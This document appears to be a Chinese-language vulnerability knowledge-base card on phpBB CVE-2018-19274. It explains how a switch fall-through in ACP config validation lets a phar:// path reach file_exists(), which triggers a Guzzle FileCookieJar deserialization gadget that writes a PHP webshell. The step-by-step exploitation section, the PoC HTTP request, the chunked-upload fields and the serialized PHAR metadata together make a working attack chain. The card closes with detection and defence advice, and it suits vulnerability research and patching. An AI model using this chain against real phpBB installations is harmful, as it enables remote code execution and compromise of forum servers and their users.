---
id: web-php-deserialization-phpbb-validate-config-switch-fallthrough-phar-guzzle-webshell
title: phpBB CVE-2018-19274：ACP validate_config_vars 的 switch 落穿使 img_imagick 走 raw 路径，phar:// 触发 Guzzle FileCookieJar 写 WebShell
type: scenario
domain: web
path: web/php/deserialization
technique: phpbb-acp-switch-fallthrough-phar-guzzle-filecookiejar
tags:
- php
- phar
- deserialization
- phpbb
- guzzle
- filecookiejar
- switch-fallthrough
- file-exists
- webshell
- cve-2018-19274
cve:
- CVE-2018-19274
severity: high
confidence: high
status: verified
affected_versions: phpBB v3.2.3 及以前（原文明确）
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V986
  verified_at: '2026-11-21T02:12:40+08:00'
  notes: 已对照原文及18/18图片核对：functions_acp.php validate_config_vars 中 absolute_path/absolute_path_writable/path/wpath 四case无break落穿，img_imagick(validate=absolute_path)保留raw值进入file_exists，phar://触发PHAR metadata反序列化；plupload chunks>=2分块上传经salt+md5(name)+ext.part预测落地路径，salt由ACP数据库备份phpbb_config取得；Guzzle FileCookieJar __destruct→save→file_put_contents写WebShell，与图18源码一致；CVE-2018-19274与原文一致；affected_versions按原文明确标注phpBB v3.2.3及以前；卡内核查无来源字段/原文链接/署名信息；dedup top候选Showdoc同gadget不同触发点，判related保留；未执行PoC。
url: /docs/web/php/deserialization/web-php-deserialization-phpbb-validate-config-switch-fallthrough-phar-guzzle-webshell/
draft: false
kb_aliases:
- CVE-2018-19274
- phpBB PHAR 反序列化
- validate_config_vars switch 穿透
- img_imagick phar
- plupload_salt 路径预测
- FileCookieJar 写 shell
---

## 一句话结论

phpBB ≤3.2.3 的 ACP 配置校验 `validate_config_vars` 中，`switch` 的 `absolute_path`/`absolute_path_writable`/`path`/`wpath` 多个 case 之间缺少 `break`，导致 `validate=absolute_path` 的 `img_imagick` 也落入 `wpath` 代码块；由于路径拼接的三元表达式只对 `wpath/path/rpath/rwpath` 前置 `$phpbb_root_path`，`img_imagick` 保留攻击者提交的原始值并被传入 `file_exists()`——提交 `phar://` 路径即触发 PHAR metadata 反序列化，配合 Guzzle `FileCookieJar::__destruct → save() → file_put_contents` 把 WebShell 写到站点目录。

## 原理

- **PHAR 触发**：PHP 在 `file_exists()`、`is_writable()` 等文件函数遇到 `phar://` 流包装器时会解析归档并 `unserialize()` metadata，无需 `include`；因此只需可控路径 + 可上传的 PHAR 文件。
- **落穿缺陷**：`phpBB3/includes/functions_acp.php::validate_config_vars()` 对每个配置项取 `validate` 类型进 `switch`：
  ```php
  case 'absolute_path':
  case 'absolute_path_writable':
  case 'path':
  case 'wpath':
      ...
      $path = in_array($config_definition['validate'], array('wpath','path','rpath','rwpath'))
            ? $phpbb_root_path . $cfg_array[$config_name]
            : $cfg_array[$config_name];
      if (!file_exists($path)) { ... }
  ```
  `case` 无 `break` 会依次执行后续代码，所以 validate 为 `absolute_path` 的字段（ACP 附件设置里的 `img_imagick`，显示名 ImageMagick path）也进入该块；三元表达式判断的是 `absolute_path` 不在数组里，走 else 分支，不拼接 `./../`，客户端值原样进入 `file_exists()`。若只提交 `upload_path`（validate=wpath），路径会变成 `./../files` 导致失败——这是该链的关键绕过点。
- **PHAR 文件落地路径可预测**：前台发帖附件使用 plupload 分块上传，`handle_upload()` 在 `chunks >= 2` 时进入分块逻辑，`temporary_filepath()` 计算：
  ```php
  sprintf('%s/%s_%s%s', $this->temporary_directory, $this->config['plupload_salt'], md5($file_name), filespec::get_extension($file_name))
  ```
  写入时再追加 `.part`。`temporary_directory` 为 `./files/plupload`，`$file_name` 与扩展名来自请求可控，`plupload_salt` 存在 `phpbb_config` 表，可通过 ACP「数据库备份」导出该表读取，于是完整路径（含 md5 文件名）可精确计算。
- **Gadget**：`GuzzleHttp\Cookie\FileCookieJar` 的 `__destruct()` 调用 `save($this->filename)`；`save()` 遍历 cookies，把满足 `getExpires() && !getDiscard()` 的 Cookie `toArray()` 后 `json_encode`，用 `file_put_contents($this->filename, ...)` 写入。metadata 控制 filename 指向 Web 根下 `shell.php`，SetCookie 的 `Expires` 值放入 `<?php ... ?>`，写入的 JSON 中该 PHP 代码段会被解析执行，形成 WebShell。
- **前提**：需要进入 ACP 的控制面板权限（社工/弱口令/钓鱼获得管理员），因此是「后台配置校验绕过 → PHAR → RCE」的后渗透链。

## 触发条件

- phpBB v3.2.3 及以前版本。
- 攻击者拥有 ACP 管理面板权限。
- `phar.readonly=Off` 仅用于本地生成 payload；目标 PHP <8.0 打开 phar 时自动反序列化 metadata。
- 能够前台上传附件（发帖），且可读取 `plupload_salt`（ACP 数据库备份）以计算落地路径。
- 站点目录对 PHP 进程可写，且写入的 `.php` 可被执行。

## 利用步骤

1. 本地生成 PHAR：stub 为 `<?php __HALT_COMPILER(); ?>`，metadata 为 `GuzzleHttp\Cookie\FileCookieJar`，`filename` 指向目标 Web 根下 `shell.php`，cookies 中 `SetCookie` 的 `Expires` 填入 `<?php phpinfo();?>`、`Discard=false`。
2. 以管理员账号登录，进入 ACP → Maintenance → Database backup，导出 `phpbb_config` 表（Data only、text、Download），正则取 `('plupload_salt', '<salt>', 0)`。
3. 前台发帖处上传 PHAR（附件 `fileupload` 字段），请求带 `chunks=3`、`chunk=0`（`chunks >= 2` 才进入分块逻辑），`name=rai4over.zip`、`real_filename=payload.phar.zip`。
4. 计算落地路径：`./files/plupload/{plupload_salt}_{md5('rai4over.zip')}{扩展名}.part`，扩展名取上传名后缀（如 `zip`）。
5. 进入 ACP → Attachment settings，抓取提交包，保留其余配置项，把 `config[img_imagick]` 改为 `phar://../files/plupload/<计算出的文件名>`。
6. 提交该配置包：`validate_config_vars` 因 switch 落穿用 raw 值执行 `file_exists('phar://...')`，触发 PHAR metadata 反序列化。
7. `FileCookieJar::__destruct` 将 JSON 内容写入 `shell.php`，访问该文件执行 PHP 代码，取得 WebShell（文章用 `<?php phpinfo();?>` 验证）。

## PoC

```http
POST /phpBB3/adm/index.php?i=acp_attachments&mode=attach&sid=<sid> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

config[allow_attachments]=1&config[upload_path]=files&...&config[img_imagick]=phar://../files/plupload/<plupload_salt>_<md5(name)>zip.part/&...&form_token=<token>
```

```text
# 前台分块上传（关键字段）
name=rai4over.zip
chunk=0
chunks=3
real_filename=payload.phar.zip
fileupload=<PHAR 字节流: <?php __HALT_COMPILER(); ?> + Guzzle FileCookieJar metadata>
```

```text
# PHAR metadata 语义（序列化后）
O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{
  s:41:"GuzzleHttp\Cookie\FileCookieJarfilename"; s:<len>:"/var/www/html/phpBB3/shell.php";
  s:52:"GuzzleHttp\Cookie\FileCookieJarstoreSessionCookies"; b:1;
  s:36:"GuzzleHttp\Cookie\CookieJarcookies"; a:1:{ i:0; O:27:"GuzzleHttp\Cookie\SetCookie":1:{
    s:33:"GuzzleHttp\Cookie\SetCookiedata"; a:3:{ s:7:"Expires"; i:1; s:7:"Discard"; b:0; s:5:"Value"; s:18:"<?php phpinfo();?>"; } } }
  s:39:"GuzzleHttp\Cookie\CookieJarstrictMode"; N;
}
# 写入 shell.php 的内容形如 [{"Expires":"<?php phpinfo();?>"}]，PHP 解析时执行代码
```

## 变体与关联

- 变体：任何 `switch` case 缺 `break` 的配置校验都可能让不同类型校验串联，形成「低信任字段走高信任分支」或反之；审计时重点看 `validate`/`type` 分发后的 fall-through。
- 变体：`file_exists`、`is_writable`、`filesize`、`md5_file` 等文件函数都可作为 phar 触发点；上传点只要能把 PHAR 落地并预测/读取路径即可。
- 变体：`plupload_salt` 还可通过其他泄露途径（备份文件、配置表泄露）获取；分块上传的命名规则 `salt_md5(name)ext.part` 是路径预测的关键。
- 关联：[[web-php-deserialization-showdoc-new-is-writeable-phar-guzzle-filecookiejar-webshell]]（同 Guzzle FileCookieJar gadget，不同触发点 new_is_writeable）。
- 关联：[[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]（同 gadget，不同入口）。
- 关联：[[web-php-deserialization-phar-file-exists-rmdirr-zip-upload-thinkphp51-rce]]（同 file_exists phar 触发与 zip 伪装上传）。
- 影响边界：需要 ACP 权限；`phar.readonly` 只限制生成端；PHP 8.0+ 对 phar metadata 反序列化行为受限时链可能失效。

## 检测与防御

- 检测：ACP 配置请求中 `config[img_imagick]` 等路径字段出现 `phar://`、`file_exists` 触发 phar 的访问日志；上传目录中出现 `.part` 的 PHAR 文件后紧跟配置提交。
- 检测：`validate_config_vars` 的 switch 是否存在 fall-through；配置验证是否对 raw 客户端值直接做文件操作。
- 防御：升级 phpBB 至修复版本（3.2.4+）；给所有 `case` 补 `break`；对路径型配置拒绝 `phar://` 等流包装器并只允许白名单目录。
- 防御：上传文件随机化且不可预测、禁止上传目录承载可执行内容；`file_exists` 前校验路径前缀（realpath 归一化）；生产环境关闭 ACP 数据库备份或限制其权限。
- 防御：PHP 8.0+ 已限制 phar metadata 自动反序列化，仍应避免在文件函数中使用用户可控路径。
